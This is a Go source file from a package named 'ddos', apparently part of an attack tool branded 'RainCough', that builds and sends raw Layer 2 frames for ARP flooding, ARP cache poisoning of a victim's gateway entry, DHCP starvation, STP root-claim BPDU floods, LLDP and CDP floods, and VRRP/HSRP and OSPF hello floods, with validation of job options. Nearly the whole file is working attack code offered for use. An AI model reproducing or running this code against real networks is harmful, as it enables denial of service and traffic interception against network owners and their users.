package ddos

import (
	"crypto/rand"
	"encoding/binary"
	"fmt"
	"net"
	"strings"
)

func padEthernet(frame []byte) []byte {
	if len(frame) >= 60 {
		return frame
	}
	return append(frame, make([]byte, 60-len(frame))...)
}

func randomMAC() net.HardwareAddr {
	m := make([]byte, 6)
	_, _ = rand.Read(m)
	m[0] = (m[0] | 0x02) & 0xfe // locally administered, unicast
	if m[0] == 0 && m[1] == 0 && m[2] == 0 && m[3] == 0 && m[4] == 0 && m[5] == 0 {
		m[5] = 1
	}
	return net.HardwareAddr(m)
}

func parseMACOption(text string) (net.HardwareAddr, error) {
	m, err := net.ParseMAC(strings.TrimSpace(text))
	if err != nil || len(m) != 6 {
		return nil, fmt.Errorf("invalid Ethernet MAC %q", text)
	}
	return m, nil
}

// buildARPFrame builds a complete Ethernet/ARP request (op=1) or reply (op=2).
// Requests use broadcast Ethernet and a zero target hardware address; replies
// use targetMAC (falling back to dstMAC when targetMAC is empty).
func buildARPFrame(srcMAC, dstMAC, targetMAC net.HardwareAddr, senderIP, targetIP net.IP, op uint16) ([]byte, error) {
	spa, tpa := senderIP.To4(), targetIP.To4()
	if len(srcMAC) != 6 || len(dstMAC) != 6 || spa == nil || tpa == nil {
		return nil, fmt.Errorf("ARP requires 6-byte MACs and IPv4 addresses")
	}
	if op != 1 && op != 2 {
		return nil, fmt.Errorf("ARP op must be 1 or 2")
	}
	frame := make([]byte, 14+28)
	copy(frame[0:6], dstMAC)
	copy(frame[6:12], srcMAC)
	binary.BigEndian.PutUint16(frame[12:14], 0x0806)
	arp := frame[14:]
	binary.BigEndian.PutUint16(arp[0:2], 1)     // Ethernet
	binary.BigEndian.PutUint16(arp[2:4], 0x800) // IPv4
	arp[4], arp[5] = 6, 4
	binary.BigEndian.PutUint16(arp[6:8], op)
	copy(arp[8:14], srcMAC)
	copy(arp[14:18], spa)
	if op == 2 {
		tha := targetMAC
		if len(tha) != 6 {
			tha = dstMAC
		}
		copy(arp[18:24], tha)
	}
	copy(arp[24:28], tpa)
	return padEthernet(frame), nil
}

// buildDHCPDiscoverFrame creates a broadcast DHCPv4 DISCOVER with a random
// client identity represented by clientMAC. The supplied xid is placed both in
// the DHCP header and the outer IPv4 ID so responses can be correlated.
func buildDHCPDiscoverFrame(clientMAC net.HardwareAddr, xid uint32) ([]byte, error) {
	if len(clientMAC) != 6 {
		return nil, fmt.Errorf("DHCP requires a 6-byte client MAC")
	}
	const dhcpLen = 300
	p := make([]byte, dhcpLen)
	p[0], p[1], p[2] = 1, 1, 6 // BOOTREQUEST, Ethernet, hlen
	binary.BigEndian.PutUint32(p[4:8], xid)
	binary.BigEndian.PutUint16(p[10:12], 0x8000) // broadcast flag
	copy(p[28:34], clientMAC)
	copy(p[236:240], []byte{0x63, 0x82, 0x53, 0x63})
	// DHCP Message Type = DISCOVER, Client Identifier (type 1 + MAC), and a
	// small Parameter Request List (subnet, router, DNS).
	opts := []byte{53, 1, 1, 61, 7, 1, 0, 0, 0, 0, 0, 0, 0, 55, 3, 1, 3, 6, 255}
	copy(opts[6:12], clientMAC)
	copy(p[240:], opts)
	ip, err := buildIPv4UDPPacket(net.IPv4zero, net.IPv4bcast, 68, 67, p, uint16(xid))
	if err != nil {
		return nil, err
	}
	broadcast := net.HardwareAddr{0xff, 0xff, 0xff, 0xff, 0xff, 0xff}
	frame := make([]byte, 14+len(ip))
	copy(frame[0:6], broadcast)
	copy(frame[6:12], clientMAC)
	binary.BigEndian.PutUint16(frame[12:14], 0x0800)
	copy(frame[14:], ip)
	return frame, nil
}

// buildSTPFrame builds an IEEE 802.1D Configuration BPDU inside an 802.3 LLC
// frame sent to the bridge group address 01:80:c2:00:00:00.
func buildSTPFrame(srcMAC, rootMAC net.HardwareAddr, rootPriority, bridgePriority uint16) ([]byte, error) {
	if len(srcMAC) != 6 {
		return nil, fmt.Errorf("STP requires a 6-byte source MAC")
	}
	if len(rootMAC) != 6 {
		rootMAC = srcMAC
	}
	if rootPriority > 61440 || rootPriority%4096 != 0 || bridgePriority > 61440 || bridgePriority%4096 != 0 {
		return nil, fmt.Errorf("STP priorities must be multiples of 4096 in 0..61440")
	}
	bpdu := make([]byte, 35)
	// Protocol ID 0, version 0 (STP), type 0 (Configuration BPDU), flags 0.
	binary.BigEndian.PutUint16(bpdu[5:7], rootPriority)
	copy(bpdu[7:13], rootMAC)
	// Root path cost is zero for a claim of being the root.
	binary.BigEndian.PutUint16(bpdu[17:19], bridgePriority)
	copy(bpdu[19:25], srcMAC)
	binary.BigEndian.PutUint16(bpdu[25:27], 0x8001) // port 1
	binary.BigEndian.PutUint16(bpdu[29:31], 20*256)
	binary.BigEndian.PutUint16(bpdu[31:33], 2*256)
	binary.BigEndian.PutUint16(bpdu[33:35], 15*256)
	llc := []byte{0x42, 0x42, 0x03}
	payload := append(llc, bpdu...)
	frame := make([]byte, 14+len(payload))
	copy(frame[0:6], []byte{0x01, 0x80, 0xc2, 0x00, 0x00, 0x00})
	copy(frame[6:12], srcMAC)
	binary.BigEndian.PutUint16(frame[12:14], uint16(len(payload)))
	copy(frame[14:], payload)
	return padEthernet(frame), nil
}

func appendLLDPTLV(dst []byte, typ byte, value []byte) []byte {
	h := uint16(typ)<<9 | uint16(len(value)&0x1ff)
	return append(append(dst, byte(h>>8), byte(h)), value...)
}

// buildLLDPFrame builds an LLDPDU with mandatory Chassis ID, Port ID and TTL,
// optional System Name, and End-of-LLDPDU TLVs.
func buildLLDPFrame(srcMAC net.HardwareAddr, chassisID, portID, systemName string, ttl uint16) ([]byte, error) {
	if len(srcMAC) != 6 {
		return nil, fmt.Errorf("LLDP requires a 6-byte source MAC")
	}
	var lldp []byte
	if chassisID == "" {
		lldp = appendLLDPTLV(lldp, 1, append([]byte{4}, srcMAC...))
	} else if m, err := net.ParseMAC(chassisID); err == nil && len(m) == 6 {
		lldp = appendLLDPTLV(lldp, 1, append([]byte{4}, m...))
	} else {
		b := []byte(chassisID)
		if len(b) > 255 {
			b = b[:255]
		}
		lldp = appendLLDPTLV(lldp, 1, append([]byte{7}, b...))
	}
	if portID == "" {
		portID = "RainCough"
	}
	port := []byte(portID)
	if len(port) > 255 {
		port = port[:255]
	}
	lldp = appendLLDPTLV(lldp, 2, append([]byte{5}, port...))
	var t [2]byte
	binary.BigEndian.PutUint16(t[:], ttl)
	lldp = appendLLDPTLV(lldp, 3, t[:])
	if systemName != "" {
		name := []byte(systemName)
		if len(name) > 255 {
			name = name[:255]
		}
		lldp = appendLLDPTLV(lldp, 5, name)
	}
	lldp = appendLLDPTLV(lldp, 0, nil)
	frame := make([]byte, 14+len(lldp))
	copy(frame[0:6], []byte{0x01, 0x80, 0xc2, 0x00, 0x00, 0x0e})
	copy(frame[6:12], srcMAC)
	binary.BigEndian.PutUint16(frame[12:14], 0x88cc)
	copy(frame[14:], lldp)
	return padEthernet(frame), nil
}

func interfaceIPv4(info *net.Interface) net.IP {
	addrs, err := info.Addrs()
	if err != nil {
		return nil
	}
	for _, a := range addrs {
		var ip net.IP
		switch v := a.(type) {
		case *net.IPNet:
			ip = v.IP
		case *net.IPAddr:
			ip = v.IP
		}
		if v4 := ip.To4(); v4 != nil && !v4.IsLinkLocalUnicast() {
			return v4
		}
	}
	return nil
}

func IsL2Method(id string) bool {
	switch id {
	case "arp_flood", "arp_cache_poison", "dhcp_starvation", "stp_bpdu_flood", "lldp_flood", "cdp_flood", "vrrp_hsrp_flood", "ospf_hello_flood":
		return true
	}
	return false
}

// ValidateL2Request checks shared L2 option syntax. Interface existence and
// AF_PACKET availability are validated by the selected node at execution time.
func ValidateL2Request(req *JobRequest, method string) error {
	if !IsL2Method(method) {
		return nil
	}
	iface := strings.TrimSpace(optStrRequest(req, "l2", "interface", ""))
	if iface == "" || len(iface) > 15 || strings.ContainsAny(iface, "/\\ \t\r\n") {
		return fmt.Errorf("%w: l2.interface is required (Linux interface name, max 15 chars)", ErrInvalid)
	}
	host, _, err := net.SplitHostPort(strings.TrimSpace(req.Target))
	if err != nil || net.ParseIP(host).To4() == nil {
		return fmt.Errorf("%w: L2 target host must be IPv4 (port is ignored)", ErrInvalid)
	}
	for _, key := range []string{"l2.src_mac", "l2.dst_mac", "arp.sender_mac", "arp.spoof_mac", "dhcp.client_mac", "stp.root_mac"} {
		if v := strings.TrimSpace(optStrRequest(req, strings.SplitN(key, ".", 2)[0], strings.SplitN(key, ".", 2)[1], "")); v != "" {
			if _, err := parseMACOption(v); err != nil {
				return fmt.Errorf("%w: %s: %v", ErrInvalid, key, err)
			}
		}
	}
	if strings.TrimSpace(optStrRequest(req, "arp", "sender_ip", "")) != "" {
		if net.ParseIP(strings.TrimSpace(optStrRequest(req, "arp", "sender_ip", ""))).To4() == nil {
			return fmt.Errorf("%w: arp.sender_ip must be IPv4", ErrInvalid)
		}
	}
	if op := strings.ToLower(strings.TrimSpace(optStrRequest(req, "arp", "op", "request"))); op != "request" && op != "reply" && op != "1" && op != "2" {
		return fmt.Errorf("%w: arp.op must be request or reply", ErrInvalid)
	}
	// Reject malformed STP priorities up front rather than spinning workers that
	// fail every packet.
	if method == "stp_bpdu_flood" {
		for _, key := range []string{"root_priority", "bridge_priority"} {
			v := optIntRequest(req, "stp", key, 32768)
			if v < 0 || v > 61440 || v%4096 != 0 {
				return fmt.Errorf("%w: stp.%s must be a multiple of 4096 in 0..61440", ErrInvalid, key)
			}
		}
	}
	if method == "arp_cache_poison" {
		gateway := net.ParseIP(strings.TrimSpace(optStrRequest(req, "arp", "gateway_ip", "")))
		if gateway == nil || gateway.To4() == nil {
			return fmt.Errorf("%w: arp.gateway_ip is required and must be IPv4", ErrInvalid)
		}
		victim := net.ParseIP(host)
		if v := strings.TrimSpace(optStrRequest(req, "arp", "victim_ip", "")); v != "" {
			victim = net.ParseIP(v)
		}
		if victim == nil || victim.To4() == nil {
			return fmt.Errorf("%w: arp.victim_ip must be IPv4", ErrInvalid)
		}
		if gateway.Equal(victim) {
			return fmt.Errorf("%w: ARP poison gateway_ip and victim_ip must differ", ErrInvalid)
		}
		if strings.TrimSpace(optStrRequest(req, "l2", "dst_mac", "")) == "" {
			return fmt.Errorf("%w: arp_cache_poison requires l2.dst_mac (victim Ethernet MAC)", ErrInvalid)
		}
	}
	if method == "cdp_flood" {
		ttl := optIntRequest(req, "cdp", "ttl", 180)
		if ttl < 1 || ttl > 255 {
			return fmt.Errorf("%w: cdp.ttl must be in 1..255", ErrInvalid)
		}
		caps := optIntRequest(req, "cdp", "capabilities", 8)
		if caps < 0 || uint64(caps) > uint64(^uint32(0)) {
			return fmt.Errorf("%w: cdp.capabilities must be in 0..4294967295", ErrInvalid)
		}
		for _, key := range []struct{ key, def string }{{"device_id", "RainCough"}, {"port_id", "RainCough"}, {"software_version", "RainCough CDP 1.0"}, {"platform", "RainCough"}} {
			v := optStrRequest(req, "cdp", key.key, key.def)
			if len(v) == 0 || len(v) > 255 {
				return fmt.Errorf("%w: cdp.%s must contain 1..255 bytes", ErrInvalid, key.key)
			}
		}
	}
	if method == "vrrp_hsrp_flood" {
		protocol := strings.ToLower(strings.TrimSpace(optStrRequest(req, "vrrp_hsrp", "protocol", "vrrp")))
		if protocol != "vrrp" && protocol != "hsrp" {
			return fmt.Errorf("%w: vrrp_hsrp.protocol must be vrrp or hsrp", ErrInvalid)
		}
		optionalIPv4 := func(section, key string) error {
			if v := strings.TrimSpace(optStrRequest(req, section, key, "")); v != "" {
				if ip := net.ParseIP(v); ip == nil || ip.To4() == nil {
					return fmt.Errorf("%w: %s.%s must be IPv4", ErrInvalid, section, key)
				}
			}
			return nil
		}
		if err := optionalIPv4("vrrp", "source_ip"); err != nil {
			return err
		}
		if err := optionalIPv4("hsrp", "source_ip"); err != nil {
			return err
		}
		if protocol == "vrrp" {
			if v := optIntRequest(req, "vrrp", "vrid", 1); v < 1 || v > 255 {
				return fmt.Errorf("%w: vrrp.vrid must be in 1..255", ErrInvalid)
			}
			if v := optIntRequest(req, "vrrp", "priority", 100); v < 0 || v > 255 {
				return fmt.Errorf("%w: vrrp.priority must be in 0..255", ErrInvalid)
			}
			if v := optIntRequest(req, "vrrp", "interval", 1); v < 1 || v > 255 {
				return fmt.Errorf("%w: vrrp.interval must be in 1..255", ErrInvalid)
			}
			if len(optStrRequest(req, "vrrp", "auth", "")) > 8 {
				return fmt.Errorf("%w: vrrp.auth must be at most 8 bytes", ErrInvalid)
			}
			addrs := optListRequest(req, "vrrp", "addrs")
			if len(addrs) > 16 {
				return fmt.Errorf("%w: vrrp.addrs supports at most 16 entries", ErrInvalid)
			}
			for _, a := range addrs {
				if ip := net.ParseIP(strings.TrimSpace(a)); ip == nil || ip.To4() == nil {
					return fmt.Errorf("%w: vrrp.addrs entries must be IPv4", ErrInvalid)
				}
			}
		} else {
			if v := optIntRequest(req, "hsrp", "group", 1); v < 1 || v > 255 {
				return fmt.Errorf("%w: hsrp.group must be in 1..255", ErrInvalid)
			}
			if v := optIntRequest(req, "hsrp", "priority", 100); v < 0 || v > 255 {
				return fmt.Errorf("%w: hsrp.priority must be in 0..255", ErrInvalid)
			}
			if v := optIntRequest(req, "hsrp", "opcode", 0); v < 0 || v > 2 {
				return fmt.Errorf("%w: hsrp.opcode must be in 0..2", ErrInvalid)
			}
			state := optIntRequest(req, "hsrp", "state", 16)
			if state != 0 && state != 1 && state != 2 && state != 4 && state != 8 && state != 16 {
				return fmt.Errorf("%w: hsrp.state must be 0, 1, 2, 4, 8 or 16", ErrInvalid)
			}
			for _, key := range []struct {
				name string
				def  int
			}{{"hellotime", 3}, {"holdtime", 10}} {
				if v := optIntRequest(req, "hsrp", key.name, key.def); v < 1 || v > 255 {
					return fmt.Errorf("%w: hsrp.%s must be in 1..255", ErrInvalid, key.name)
				}
			}
			if len(optStrRequest(req, "hsrp", "auth", "cisco")) > 8 {
				return fmt.Errorf("%w: hsrp.auth must be at most 8 bytes", ErrInvalid)
			}
			if ip := net.ParseIP(strings.TrimSpace(optStrRequest(req, "hsrp", "virtual_ip", ""))); ip == nil || ip.To4() == nil {
				return fmt.Errorf("%w: hsrp.virtual_ip is required and must be IPv4", ErrInvalid)
			}
		}
	}
	if method == "ospf_hello_flood" {
		for _, key := range []struct{ name, def string }{{"router_id", ""}, {"area_id", "0.0.0.0"}, {"network_mask", "255.255.255.0"}, {"designated_router", "0.0.0.0"}, {"backup_designated_router", "0.0.0.0"}, {"source_ip", ""}} {
			if v := strings.TrimSpace(optStrRequest(req, "ospf", key.name, key.def)); v != "" {
				if ip := net.ParseIP(v); ip == nil || ip.To4() == nil {
					return fmt.Errorf("%w: ospf.%s must be IPv4", ErrInvalid, key.name)
				}
			}
		}
		for _, key := range []struct {
			name string
			def  int
		}{{"hello_interval", 10}, {"dead_interval", 40}} {
			if v := optIntRequest(req, "ospf", key.name, key.def); v < 1 || v > 65535 {
				return fmt.Errorf("%w: ospf.%s must be in 1..65535", ErrInvalid, key.name)
			}
		}
		if v := optIntRequest(req, "ospf", "router_priority", 1); v < 0 || v > 255 {
			return fmt.Errorf("%w: ospf.router_priority must be in 0..255", ErrInvalid)
		}
		neighbors := optListRequest(req, "ospf", "neighbors")
		if len(neighbors) > 64 {
			return fmt.Errorf("%w: ospf.neighbors supports at most 64 entries", ErrInvalid)
		}
		for _, n := range neighbors {
			if ip := net.ParseIP(strings.TrimSpace(n)); ip == nil || ip.To4() == nil {
				return fmt.Errorf("%w: ospf.neighbors entries must be IPv4", ErrInvalid)
			}
		}
	}
	return nil
}

// Request-level option helpers are shared by start-time validation, which
// happens before a live job object exists.
func optStrRequest(req *JobRequest, section, key, def string) string {
	if m, ok := req.Options[section].(map[string]any); ok {
		if v, ok := m[key].(string); ok && v != "" {
			return v
		}
	}
	return def
}

func optIntRequest(req *JobRequest, section, key string, def int) int {
	if m, ok := req.Options[section].(map[string]any); ok {
		switch v := m[key].(type) {
		case float64:
			return int(v)
		case int:
			return v
		}
	}
	return def
}

func optListRequest(req *JobRequest, section, key string) []string {
	if m, ok := req.Options[section].(map[string]any); ok {
		if arr, ok := m[key].([]any); ok {
			out := make([]string, 0, len(arr))
			for _, x := range arr {
				if s, ok := x.(string); ok {
					out = append(out, s)
				}
			}
			return out
		}
		if arr, ok := m[key].([]string); ok {
			return arr
		}
	}
	return nil
}

func sendL2Packet(j *job) (int, error) {
	ifaceName := strings.TrimSpace(optStr(j, "l2", "interface", ""))
	info, err := net.InterfaceByName(ifaceName)
	if err != nil {
		return 0, fmt.Errorf("L2 interface %q: %w", ifaceName, err)
	}
	src := info.HardwareAddr
	if v := strings.TrimSpace(optStr(j, "l2", "src_mac", "")); v != "" {
		src, err = parseMACOption(v)
		if err != nil {
			return 0, err
		}
	}
	host, _, err := net.SplitHostPort(j.req.Target)
	if err != nil {
		return 0, err
	}
	targetIP := net.ParseIP(host).To4()
	if targetIP == nil {
		return 0, fmt.Errorf("L2 target must be IPv4")
	}
	var frame []byte
	switch j.req.Method {
	case "arp_flood":
		senderMAC := randomMAC()
		if v := strings.TrimSpace(optStr(j, "arp", "sender_mac", "")); v != "" {
			senderMAC, err = parseMACOption(v)
			if err != nil {
				return 0, err
			}
		}
		senderIP := interfaceIPv4(info)
		if v := strings.TrimSpace(optStr(j, "arp", "sender_ip", "")); v != "" {
			senderIP = net.ParseIP(v).To4()
		}
		if senderIP == nil {
			return 0, fmt.Errorf("ARP sender IPv4 unavailable; set arp.sender_ip")
		}
		dst := net.HardwareAddr{0xff, 0xff, 0xff, 0xff, 0xff, 0xff}
		if v := strings.TrimSpace(optStr(j, "l2", "dst_mac", "")); v != "" {
			dst, err = parseMACOption(v)
			if err != nil {
				return 0, err
			}
		}
		op := uint16(1)
		switch strings.ToLower(strings.TrimSpace(optStr(j, "arp", "op", "request"))) {
		case "reply", "2":
			op = 2
		}
		frame, err = buildARPFrame(senderMAC, dst, nil, senderIP, targetIP, op)
	case "arp_cache_poison":
		spoofMAC := src
		if v := strings.TrimSpace(optStr(j, "arp", "spoof_mac", "")); v != "" {
			spoofMAC, err = parseMACOption(v)
			if err != nil {
				return 0, err
			}
		}
		if len(spoofMAC) != 6 {
			return 0, fmt.Errorf("arp_cache_poison needs arp.spoof_mac or an interface with a 6-byte MAC")
		}
		gatewayIP := net.ParseIP(strings.TrimSpace(optStr(j, "arp", "gateway_ip", ""))).To4()
		if gatewayIP == nil {
			return 0, fmt.Errorf("arp_cache_poison requires IPv4 arp.gateway_ip")
		}
		victimIP := targetIP
		if v := strings.TrimSpace(optStr(j, "arp", "victim_ip", "")); v != "" {
			victimIP = net.ParseIP(v).To4()
			if victimIP == nil {
				return 0, fmt.Errorf("arp.victim_ip must be IPv4")
			}
		}
		victimMAC, e := parseMACOption(optStr(j, "l2", "dst_mac", ""))
		if e != nil {
			return 0, fmt.Errorf("arp_cache_poison requires l2.dst_mac (victim Ethernet MAC)")
		}
		// Unsolicited reply: "gatewayIP is at spoofMAC", sent to victim.
		frame, err = buildARPFrame(spoofMAC, victimMAC, victimMAC, gatewayIP, victimIP, 2)
	case "dhcp_starvation":
		clientMAC := randomMAC()
		if v := strings.TrimSpace(optStr(j, "dhcp", "client_mac", "")); v != "" {
			clientMAC, err = parseMACOption(v)
			if err != nil {
				return 0, err
			}
		}
		var xidBytes [4]byte
		_, _ = rand.Read(xidBytes[:])
		frame, err = buildDHCPDiscoverFrame(clientMAC, binary.BigEndian.Uint32(xidBytes[:]))
	case "stp_bpdu_flood":
		if len(src) != 6 {
			return 0, fmt.Errorf("interface %q has no 6-byte Ethernet source MAC; set l2.src_mac", ifaceName)
		}
		rootMAC := src
		if v := strings.TrimSpace(optStr(j, "stp", "root_mac", "")); v != "" {
			rootMAC, err = parseMACOption(v)
			if err != nil {
				return 0, err
			}
		}
		frame, err = buildSTPFrame(src, rootMAC, uint16(optInt(j, "stp", "root_priority", 32768)), uint16(optInt(j, "stp", "bridge_priority", 32768)))
	case "lldp_flood":
		if len(src) != 6 {
			return 0, fmt.Errorf("interface %q has no 6-byte Ethernet source MAC; set l2.src_mac", ifaceName)
		}
		portID := strings.TrimSpace(optStr(j, "lldp", "port_id", ifaceName))
		ttl := optInt(j, "lldp", "ttl", 120)
		if ttl < 1 || ttl > 65535 {
			return 0, fmt.Errorf("lldp.ttl must be in 1..65535")
		}
		frame, err = buildLLDPFrame(src, optStr(j, "lldp", "chassis_id", ""), portID, optStr(j, "lldp", "system_name", "RainCough"), uint16(ttl))
	case "cdp_flood":
		if len(src) != 6 {
			return 0, fmt.Errorf("interface %q has no 6-byte Ethernet source MAC; set l2.src_mac", ifaceName)
		}
		ttl := optInt(j, "cdp", "ttl", 180)
		if ttl < 1 || ttl > 255 {
			return 0, fmt.Errorf("cdp.ttl must be in 1..255")
		}
		capsInt := optInt(j, "cdp", "capabilities", 8)
		if capsInt < 0 || uint64(capsInt) > uint64(^uint32(0)) {
			return 0, fmt.Errorf("cdp.capabilities must be in 0..4294967295")
		}
		frame, err = buildCDPFrame(src,
			optStr(j, "cdp", "device_id", "RainCough"), optStr(j, "cdp", "port_id", ifaceName),
			optStr(j, "cdp", "software_version", "RainCough CDP 1.0"), optStr(j, "cdp", "platform", "RainCough"),
			uint8(ttl), uint32(capsInt))
	case "vrrp_hsrp_flood":
		protocol := strings.ToLower(strings.TrimSpace(optStr(j, "vrrp_hsrp", "protocol", "vrrp")))
		if protocol != "vrrp" && protocol != "hsrp" {
			return 0, fmt.Errorf("vrrp_hsrp.protocol must be vrrp or hsrp")
		}
		senderIP := interfaceIPv4(info)
		if v := strings.TrimSpace(optStr(j, protocol, "source_ip", "")); v != "" {
			senderIP = net.ParseIP(v).To4()
		}
		if senderIP == nil {
			return 0, fmt.Errorf("IPv4 source unavailable; set %s.source_ip", protocol)
		}
		if protocol == "hsrp" {
			if len(src) != 6 {
				return 0, fmt.Errorf("interface %q has no 6-byte Ethernet source MAC; set l2.src_mac", ifaceName)
			}
			vip := net.ParseIP(strings.TrimSpace(optStr(j, "hsrp", "virtual_ip", ""))).To4()
			if vip == nil {
				return 0, fmt.Errorf("hsrp.virtual_ip is required and must be IPv4")
			}
			frame, err = buildHSRPFrame(src, senderIP, vip,
				byte(optInt(j, "hsrp", "group", 1)), byte(optInt(j, "hsrp", "opcode", 0)), byte(optInt(j, "hsrp", "state", 16)),
				byte(optInt(j, "hsrp", "hellotime", 3)), byte(optInt(j, "hsrp", "holdtime", 10)),
				byte(optInt(j, "hsrp", "priority", 100)), optStr(j, "hsrp", "auth", "cisco"))
		} else {
			vrid := optInt(j, "vrrp", "vrid", 1)
			if vrid < 1 || vrid > 255 {
				return 0, fmt.Errorf("vrrp.vrid must be in 1..255")
			}
			ethSrc := vrrpVirtualMAC(byte(vrid))
			if v := strings.TrimSpace(optStr(j, "vrrp", "src_mac", "")); v != "" {
				ethSrc, err = parseMACOption(v)
				if err != nil {
					return 0, err
				}
			}
			var addrs []net.IP
			for _, text := range optList(j, "vrrp", "addrs") {
				ip := net.ParseIP(strings.TrimSpace(text))
				if ip == nil || ip.To4() == nil {
					return 0, fmt.Errorf("vrrp.addrs entries must be IPv4")
				}
				addrs = append(addrs, ip.To4())
			}
			if len(addrs) == 0 {
				addrs = []net.IP{senderIP}
			}
			frame, err = buildVRRPFrame(ethSrc, senderIP, byte(vrid), byte(optInt(j, "vrrp", "priority", 100)),
				byte(optInt(j, "vrrp", "interval", 1)), addrs, optStr(j, "vrrp", "auth", ""))
		}
	case "ospf_hello_flood":
		if len(src) != 6 {
			return 0, fmt.Errorf("interface %q has no 6-byte Ethernet source MAC; set l2.src_mac", ifaceName)
		}
		senderIP := interfaceIPv4(info)
		if v := strings.TrimSpace(optStr(j, "ospf", "source_ip", "")); v != "" {
			senderIP = net.ParseIP(v).To4()
		}
		if senderIP == nil {
			return 0, fmt.Errorf("IPv4 source unavailable; set ospf.source_ip")
		}
		routerID := senderIP
		if v := strings.TrimSpace(optStr(j, "ospf", "router_id", "")); v != "" {
			routerID = net.ParseIP(v).To4()
		}
		areaID := net.ParseIP(optStr(j, "ospf", "area_id", "0.0.0.0")).To4()
		mask := net.ParseIP(optStr(j, "ospf", "network_mask", "255.255.255.0")).To4()
		dr := net.ParseIP(optStr(j, "ospf", "designated_router", "0.0.0.0")).To4()
		bdr := net.ParseIP(optStr(j, "ospf", "backup_designated_router", "0.0.0.0")).To4()
		var neighbors []net.IP
		for _, text := range optList(j, "ospf", "neighbors") {
			ip := net.ParseIP(strings.TrimSpace(text)).To4()
			if ip == nil {
				return 0, fmt.Errorf("ospf.neighbors entries must be IPv4")
			}
			neighbors = append(neighbors, ip)
		}
		frame, err = buildOSPFHelloFrame(src, senderIP, routerID, areaID, mask, dr, bdr,
			uint16(optInt(j, "ospf", "hello_interval", 10)), uint16(optInt(j, "ospf", "dead_interval", 40)),
			byte(optInt(j, "ospf", "router_priority", 1)), neighbors)
	default:
		return 0, fmt.Errorf("unsupported L2 method")
	}
	if err != nil {
		return 0, err
	}
	if err := sendRawL2(ifaceName, frame); err != nil {
		return 0, err
	}
	return len(frame), nil
}
